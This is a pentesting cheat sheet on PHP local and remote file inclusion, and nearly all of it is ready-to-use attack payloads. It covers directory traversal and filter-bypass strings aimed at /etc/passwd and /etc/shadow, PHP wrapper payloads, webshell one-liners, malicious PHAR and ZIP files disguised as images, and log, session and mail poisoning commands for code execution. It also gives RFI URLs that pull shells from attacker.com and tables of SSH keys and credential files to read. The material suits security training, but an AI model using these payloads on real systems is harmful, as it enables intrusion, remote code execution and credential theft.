# File Inclusion

> File Inclusion vulnerabilities allow an attacker to include files on a server through the web browser. This occurs when an application uses user-supplied input to construct file paths without proper sanitization. The two main types are Local File Inclusion (LFI), which reads files from the local server, and Remote File Inclusion (RFI), which loads files from external sources. These vulnerabilities can lead to sensitive data exposure, source code disclosure, and remote code execution.

## Summary

* [Tools](#tools)
* [Local File Inclusion (LFI)](#local-file-inclusion-lfi)
    * [Basic LFI Payloads](#basic-lfi-payloads)
    * [Null Byte Bypass](#null-byte-bypass)
    * [Double Encoding Bypass](#double-encoding-bypass)
    * [Path Truncation](#path-truncation)
    * [Filter Bypass Techniques](#filter-bypass-techniques)
* [PHP Wrappers](#php-wrappers)
    * [php://filter](#phpfilter)
    * [php://input](#phpinput)
    * [data://](#data)
    * [expect://](#expect)
    * [phar://](#phar)
    * [zip://](#zip)
* [LFI to RCE](#lfi-to-rce)
    * [Log Poisoning](#log-poisoning)
    * [Session Poisoning](#session-poisoning)
    * [/proc/self/environ](#procselfenviron)
    * [PHP Temporary File Upload](#php-temporary-file-upload)
    * [Via phpinfo()](#via-phpinfo)
    * [Via Email](#via-email)
* [Remote File Inclusion (RFI)](#remote-file-inclusion-rfi)
* [Interesting Files to Read](#interesting-files-to-read)
    * [Linux](#linux)
    * [Windows](#windows)
    * [Application-Specific Files](#application-specific-files)
* [LFI via ZIP and PHAR](#lfi-via-zip-and-phar)
* [Automated LFI Tools](#automated-lfi-tools)
* [Labs](#labs)
* [References](#references)


## Tools

* [P0cL4bs/kadimus](https://github.com/P0cL4bs/kadimus) - LFI scanner and exploitation tool
* [kurobeats/fimap](https://github.com/kurobeats/fimap) - Local and Remote File Inclusion exploit tool
* [D35m0nd142/LFISuite](https://github.com/D35m0nd142/LFISuite) - LFI exploitation and scanner suite
* [OsandaMalith/LFiFreak](https://github.com/OsandaMalith/LFiFreak) - LFI exploitation with automatic log poisoning
* [mzfr/liffy](https://github.com/mzfr/liffy) - Local File Inclusion exploitation tool
* [lightos/Panoptic](https://github.com/lightos/Panoptic) - Automated testing for LFI vulnerability


## Local File Inclusion (LFI)

### Basic LFI Payloads

The most common LFI vulnerability occurs in PHP applications with code like:

```php
<?php include($_GET['page']); ?>
<?php include($_GET['page'] . '.php'); ?>
```

**Standard traversal payloads:**

```
http://target.com/index.php?page=../../../etc/passwd
http://target.com/index.php?page=../../../etc/shadow
http://target.com/index.php?page=../../../etc/hosts
http://target.com/index.php?page=....//....//....//etc/passwd
http://target.com/index.php?page=..///////..////..//////etc/passwd
```

**Depth escalation (when you don't know how deep you are):**

```
../etc/passwd
../../etc/passwd
../../../etc/passwd
../../../../etc/passwd
../../../../../etc/passwd
../../../../../../etc/passwd
../../../../../../../etc/passwd
../../../../../../../../etc/passwd
```

**Absolute path (bypass relative path restrictions):**

```
http://target.com/index.php?page=/etc/passwd
http://target.com/index.php?page=/etc/shadow
```

### Null Byte Bypass

When the application appends an extension (e.g., `.php`), use a null byte to terminate the string early. Works on PHP < 5.3.4:

```
http://target.com/index.php?page=../../../etc/passwd%00
http://target.com/index.php?page=../../../etc/passwd%00.php
http://target.com/index.php?page=../../../etc/passwd%2500
```

### Double Encoding Bypass

When the application URL-decodes input once and WAF/filter decodes separately:

```
# Single encoding
..%2f..%2f..%2fetc%2fpasswd
..%2f..%2f..%2fetc/passwd

# Double encoding
..%252f..%252f..%252fetc%252fpasswd
%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd

# Mixed encoding
..%c0%af..%c0%af..%c0%afetc/passwd     (overlong UTF-8)
..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc/passwd  (fullwidth solidus)

# Unicode/UTF-8 normalization
..%c1%9c..%c1%9c..%c1%9cetc/passwd
%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd
```

### Path Truncation

PHP < 5.3 has a maximum path length. Characters beyond the limit are truncated:

```
# Linux: 4096 bytes, Windows: 256 bytes
http://target.com/index.php?page=../../../etc/passwd/./././././././.[...repeat to 4096+ chars]
http://target.com/index.php?page=../../../etc/passwd................[...repeat]
http://target.com/index.php?page=../../../etc/passwd/../../../../../../../../../../../../..[...repeat]
```

**Generate truncation payload:**

```python
# Generate a path that truncates the appended extension
payload = "../../../etc/passwd" + "/." * 2048
print(payload)
```

### Filter Bypass Techniques

**Traversal sequence stripped once:**

```
....//....//....//etc/passwd
....\/....\/....\/etc/passwd
..../\..../\..../\etc/passwd
....\\....\\....\\etc/passwd
```

**Keyword blacklist bypass:**

```
# /etc/passwd blocked
/etc/p%61sswd
/etc/pass%77d
/e%74c/passwd
/etc/passwd%00
```

**Slash replaced:**

```
..%2f..%2f..%2fetc%2fpasswd
..%5c..%5c..%5cetc%5cpasswd      (backslash)
..%252f..%252f..%252fetc%252fpasswd
```

**Dot-dot stripped:**

```
..../....//etc/passwd
..%00/..%00/etc/passwd
%2e%2e/%2e%2e/%2e%2e/etc/passwd
```


## PHP Wrappers

PHP wrappers provide powerful LFI exploitation capabilities. They work even without directory traversal.

### php://filter

Read source code as base64 (avoids PHP execution of the included file):

```
php://filter/convert.base64-encode/resource=index.php
php://filter/convert.base64-encode/resource=config.php
php://filter/convert.base64-encode/resource=../config.php
php://filter/convert.base64-encode/resource=db.php
```

**URL:**

```
http://target.com/index.php?page=php://filter/convert.base64-encode/resource=index
http://target.com/index.php?page=php://filter/convert.base64-encode/resource=config
```

**Chained filters for bypass:**

```
php://filter/read=string.rot13/resource=index.php
php://filter/convert.iconv.utf-8.utf-16/resource=index.php
php://filter/zlib.deflate/convert.base64-encode/resource=index.php

# Chain multiple filters
php://filter/convert.base64-encode|convert.base64-encode/resource=index.php
```

**php://filter RCE via filter chain (PHP 7.0+, no file write needed):**

```
# Generate a chain that creates arbitrary content when decoded
# Tool: https://github.com/synacktiv/php_filter_chain_generator
python3 php_filter_chain_generator.py --chain '<?php system($_GET["cmd"]); ?>'
```

### php://input

Requires `allow_url_include=On`. Send PHP code in the POST body:

```
POST /index.php?page=php://input HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded

<?php system('id'); ?>
```

```bash
curl -X POST "http://target.com/index.php?page=php://input" --data "<?php system('id'); ?>"
```

### data://

Requires `allow_url_include=On`. Embed code directly in the URL:

```
data://text/plain,<?php system('id'); ?>
data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==
```

**URL:**

```
http://target.com/index.php?page=data://text/plain,<?php system('id'); ?>
http://target.com/index.php?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==
```

### expect://

Requires `expect` extension (rarely enabled). Executes system commands directly:

```
http://target.com/index.php?page=expect://id
http://target.com/index.php?page=expect://ls -la
```

### phar://

Access files inside a PHAR archive. Can trigger deserialization when the PHAR metadata is loaded:

```
http://target.com/index.php?page=phar://uploads/archive.jpg/shell.php
```

**Create a malicious PHAR:**

```php
<?php
$phar = new Phar('shell.phar');
$phar->startBuffering();
$phar->addFromString('shell.php', '<?php system($_GET["cmd"]); ?>');
$phar->setStub('<?php __HALT_COMPILER(); ?>');
$phar->stopBuffering();
// Rename to .jpg for upload
rename('shell.phar', 'shell.jpg');
```

**PHAR deserialization (CVE-2018-19518 pattern):**

```php
<?php
class Exploit {
    public function __destruct() {
        system('id');
    }
}
$phar = new Phar('exploit.phar');
$phar->startBuffering();
$phar->setStub('GIF89a<?php __HALT_COMPILER(); ?>');
$phar->setMetadata(new Exploit());
$phar->addFromString('test.txt', 'test');
$phar->stopBuffering();
```

### zip://

Access files within a ZIP archive:

```
http://target.com/index.php?page=zip://uploads/archive.jpg%23shell.php
http://target.com/index.php?page=zip://uploads/archive.zip%23shell.php
```

**Create the ZIP payload:**

```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php
zip archive.jpg shell.php
# Upload archive.jpg, then include via zip:// wrapper
```


## LFI to RCE

### Log Poisoning

Inject PHP code into log files, then include the log via LFI.

**Apache access log (`/var/log/apache2/access.log`):**

```bash
# Inject PHP into User-Agent
curl -A "<?php system(\$_GET['cmd']); ?>" http://target.com/
# Include the poisoned log
curl "http://target.com/index.php?page=/var/log/apache2/access.log&cmd=id"
```

**Apache error log (`/var/log/apache2/error.log`):**

```bash
# Trigger an error with PHP in the URL
curl "http://target.com/<?php system(\$_GET['cmd']); ?>"
# Include the error log
curl "http://target.com/index.php?page=/var/log/apache2/error.log&cmd=id"
```

**Nginx access log (`/var/log/nginx/access.log`):**

```bash
curl -A "<?php system(\$_GET['cmd']); ?>" http://target.com/
curl "http://target.com/index.php?page=/var/log/nginx/access.log&cmd=id"
```

**SSH auth log (`/var/log/auth.log`):**

```bash
# Inject PHP via SSH username
ssh '<?php system($_GET["cmd"]); ?>'@target.com
# Include auth.log
curl "http://target.com/index.php?page=/var/log/auth.log&cmd=id"
```

**Mail log (`/var/log/mail.log`):**

```bash
# Send email with PHP in subject or body
swaks --to root@target.com --from attacker@evil.com --header "Subject: <?php system(\$_GET['cmd']); ?>" --server target.com
# Include mail log
curl "http://target.com/index.php?page=/var/log/mail.log&cmd=id"
```

**Common log file paths:**

| Service | Path |
|---------|------|
| Apache | `/var/log/apache2/access.log`, `/var/log/apache/access.log`, `/var/log/httpd/access_log` |
| Apache Error | `/var/log/apache2/error.log`, `/var/log/httpd/error_log` |
| Nginx | `/var/log/nginx/access.log`, `/var/log/nginx/error.log` |
| SSH | `/var/log/auth.log`, `/var/log/secure` |
| Mail | `/var/log/mail.log`, `/var/log/maillog` |
| FTP | `/var/log/vsftpd.log`, `/var/log/proftpd/proftpd.log` |
| PHP | `/var/log/php-fpm.log`, `/var/log/php_errors.log` |

### Session Poisoning

Write PHP code into the session file, then include it:

```bash
# Set a session variable containing PHP code
curl -b "PHPSESSID=attacker" "http://target.com/index.php?lang=<?php system(\$_GET['cmd']); ?>"

# Include the session file (default paths)
curl "http://target.com/index.php?page=/tmp/sess_attacker&cmd=id"
curl "http://target.com/index.php?page=/var/lib/php/sessions/sess_attacker&cmd=id"
curl "http://target.com/index.php?page=/var/lib/php5/sess_attacker&cmd=id"
```

### /proc/self/environ

If `/proc/self/environ` is readable, inject PHP via the `User-Agent` header:

```bash
curl -A "<?php system(\$_GET['cmd']); ?>" "http://target.com/index.php?page=/proc/self/environ&cmd=id"
```

Other useful `/proc` files:

```
/proc/self/cmdline    → see the running command
/proc/self/fd/0-9     → open file descriptors (may include logs, temp files)
/proc/self/cwd        → symlink to the current working directory
/proc/version         → kernel version
/proc/net/tcp         → active network connections
/proc/sched_debug     → process information
```

### PHP Temporary File Upload

PHP creates temporary files during multipart uploads at `/tmp/phpXXXXXX`. Race condition: include the temp file before PHP deletes it after the request completes.

```bash
# Upload a file with PHP code and simultaneously try to include the temp file
curl -F "file=@shell.php" "http://target.com/index.php?page=/tmp/phpXXXXXX"
```

Brute-force the random suffix or use `phpinfo()` to leak the temp filename.

### Via phpinfo()

If `phpinfo()` is accessible and LFI exists, the temp file path is disclosed during upload:

1. Upload a file containing PHP code to the `phpinfo()` page
2. `phpinfo()` shows `$_FILES` with the temp path
3. Race to include the temp file via LFI before PHP cleans it up

**Tool:** [insomnia-security/LFI-phpinfo-RCE](https://github.com/insomnia-security/LFI-phpinfo-RCE)

### Via Email

If SMTP is running locally, send an email with PHP code and include the mail spool:

```bash
swaks --to www-data@target.com --from attacker@evil.com --body '<?php system($_GET["cmd"]); ?>' --server target.com
# Include the mail spool
curl "http://target.com/index.php?page=/var/spool/mail/www-data&cmd=id"
curl "http://target.com/index.php?page=/var/mail/www-data&cmd=id"
```


## Remote File Inclusion (RFI)

Requires `allow_url_include=On` in PHP. Include a remote file containing malicious code:

```
http://target.com/index.php?page=http://attacker.com/shell.txt
http://target.com/index.php?page=http://attacker.com/shell.txt%00
http://target.com/index.php?page=http://attacker.com/shell
```

**Bypass URL validation:**

```
# Using @ to bypass domain checks
http://target.com/index.php?page=http://target.com@attacker.com/shell.txt

# Using URL fragments
http://target.com/index.php?page=http://attacker.com/shell.txt#

# Using URL parameters
http://target.com/index.php?page=http://attacker.com/shell.txt?

# Protocol variations
http://target.com/index.php?page=https://attacker.com/shell.txt
http://target.com/index.php?page=ftp://attacker.com/shell.txt
```

**SMB-based RFI (Windows targets):**

```
http://target.com/index.php?page=\\attacker.com\share\shell.php
http://target.com/index.php?page=//attacker.com/share/shell.php
```


## Interesting Files to Read

### Linux

| File | Description |
|------|-------------|
| `/etc/passwd` | User accounts (always readable) |
| `/etc/shadow` | Password hashes (requires root) |
| `/etc/group` | Group memberships |
| `/etc/hostname` | Server hostname |
| `/etc/hosts` | Host file |
| `/etc/crontab` | Scheduled tasks |
| `/etc/ssh/sshd_config` | SSH configuration |
| `/etc/ssh/ssh_host_rsa_key` | SSH private key |
| `/root/.ssh/id_rsa` | Root SSH private key |
| `/root/.ssh/authorized_keys` | Root authorized keys |
| `/root/.bash_history` | Root command history |
| `/home/<user>/.bash_history` | User command history |
| `/home/<user>/.ssh/id_rsa` | User SSH private key |
| `/proc/self/environ` | Environment variables |
| `/proc/self/cmdline` | Running command |
| `/proc/version` | Kernel version |
| `/proc/net/tcp` | Active TCP connections |
| `/etc/apache2/apache2.conf` | Apache config |
| `/etc/nginx/nginx.conf` | Nginx config |
| `/etc/mysql/my.cnf` | MySQL config |
| `/var/lib/mysql/mysql/user.MYD` | MySQL user hashes |
| `/etc/redis/redis.conf` | Redis config |
| `/etc/postgresql/*/main/pg_hba.conf` | PostgreSQL auth config |

### Windows

| File | Description |
|------|-------------|
| `C:\Windows\win.ini` | Windows initialization (always readable) |
| `C:\Windows\system.ini` | System initialization |
| `C:\Windows\System32\config\SAM` | Password hashes (requires SYSTEM) |
| `C:\Windows\System32\config\SYSTEM` | System registry hive |
| `C:\Windows\System32\config\RegBack\SAM` | SAM backup |
| `C:\Windows\repair\SAM` | Repair SAM copy |
| `C:\Windows\System32\drivers\etc\hosts` | Hosts file |
| `C:\inetpub\wwwroot\web.config` | IIS web configuration |
| `C:\inetpub\logs\LogFiles\` | IIS logs |
| `C:\xampp\apache\conf\httpd.conf` | XAMPP Apache config |
| `C:\xampp\mysql\data\mysql\user.MYD` | XAMPP MySQL users |
| `C:\Users\<user>\.ssh\id_rsa` | SSH private key |
| `C:\ProgramData\MySQL\MySQL Server *\my.ini` | MySQL config |
| `C:\Windows\debug\NetSetup.log` | Domain join info |
| `C:\Windows\Panther\Unattend.xml` | Unattended install (may have passwords) |
| `C:\Windows\Panther\unattend\Unattend.xml` | Same as above |

### Application-Specific Files

```
# WordPress
wp-config.php
wp-includes/version.php

# Joomla
configuration.php

# Drupal
sites/default/settings.php

# Laravel
.env
storage/logs/laravel.log

# Django
settings.py

# Rails
config/database.yml
config/secrets.yml
config/master.key

# Node.js
.env
package.json
config.json

# Tomcat
/WEB-INF/web.xml
/META-INF/context.xml
/WEB-INF/classes/application.properties
conf/tomcat-users.xml

# .NET
web.config
appsettings.json
connectionstrings.config
```


## LFI via ZIP and PHAR

**ZIP wrapper:**

```bash
# Create a ZIP with a PHP shell inside
echo '<?php system($_GET["cmd"]); ?>' > shell.php
zip shell.jpg shell.php
rm shell.php

# Upload shell.jpg then access via LFI
# zip://path_to_zip%23file_inside_zip
http://target.com/index.php?page=zip://uploads/shell.jpg%23shell.php&cmd=id
```

**PHAR wrapper (triggers deserialization):**

```php
<?php
// Generate PHAR with PHP code
$phar = new Phar('shell.phar');
$phar->startBuffering();
$phar->addFromString('shell.php', '<?php system($_GET["cmd"]); ?>');
$phar->setStub('GIF89a<?php __HALT_COMPILER(); ?>');
$phar->stopBuffering();
rename('shell.phar', 'shell.gif');
?>
```

```
http://target.com/index.php?page=phar://uploads/shell.gif/shell.php&cmd=id
```


## Automated LFI Tools

**kadimus:**

```bash
kadimus -u "http://target.com/index.php?page=" -A "<?php system('id'); ?>"
```

**LFISuite:**

```bash
python lfisuite.py --url "http://target.com/index.php?page=FUZZ" --method auto
```

**ffuf for LFI wordlist fuzzing:**

```bash
ffuf -u "http://target.com/index.php?page=FUZZ" -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt -mc 200 -fs 0
```

**Burp Suite LFI scanner** — Active scan with "File path traversal" audit item enabled.

**wfuzz:**

```bash
wfuzz -c -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt --hc 404 "http://target.com/index.php?page=FUZZ"
```


## Labs

* [PortSwigger Web Security Academy - File Path Traversal](https://portswigger.net/web-security/file-path-traversal)
* [HackTheBox - LFI challenges](https://www.hackthebox.com)
* [OWASP WebGoat](https://owasp.org/www-project-webgoat/)
* [PentesterLab - File Inclusion exercises](https://pentesterlab.com)
* [TryHackMe - File Inclusion](https://tryhackme.com)


## References

* [PayloadsAllTheThings - File Inclusion](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion)
* [HackTricks - File Inclusion](https://book.hacktricks.wiki/en/pentesting-web/file-inclusion/index.html)
* [OWASP - Testing for LFI](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11.1-Testing_for_Local_File_Inclusion)
* [PHP Filter Chain Generator](https://github.com/synacktiv/php_filter_chain_generator)
* [LFI-phpinfo-RCE](https://github.com/insomnia-security/LFI-phpinfo-RCE)
* [Seclists LFI wordlists](https://github.com/danielmiessler/SecLists/tree/master/Fuzzing/LFI)
